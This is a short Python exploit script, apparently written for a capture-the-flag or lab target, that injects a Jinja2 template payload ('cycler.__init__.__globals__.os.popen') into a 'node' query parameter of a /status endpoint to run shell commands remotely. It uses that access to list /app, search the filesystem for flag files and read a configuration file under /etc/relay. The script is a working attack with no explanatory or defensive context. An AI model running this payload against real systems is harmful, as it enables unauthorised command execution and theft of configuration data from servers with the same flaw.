import urllib.request,urllib.parse,sys,re
T="<TARGET_IP>"
def rce(cmd):
    node="{{cycler.__init__.__globals__.os.popen(%r).read()}}"%cmd
    u="http://%s:5723/status?"%T+urllib.parse.urlencode({"node":node})
    h=urllib.request.urlopen(u,timeout=15).read().decode(errors="replace")
    h=re.sub(r"<[^>]+>","",h)
    m=re.search(r"Last check-in for node\s*(.*)",h,re.S)
    return (m.group(1).strip() if m else h.strip())
print(rce("ls -la /app 2>&1; echo ===FIND===; find / -name '*flag*' 2>/dev/null; echo ===CONF===; cat /etc/relay/pipeline.conf 2>&1"))
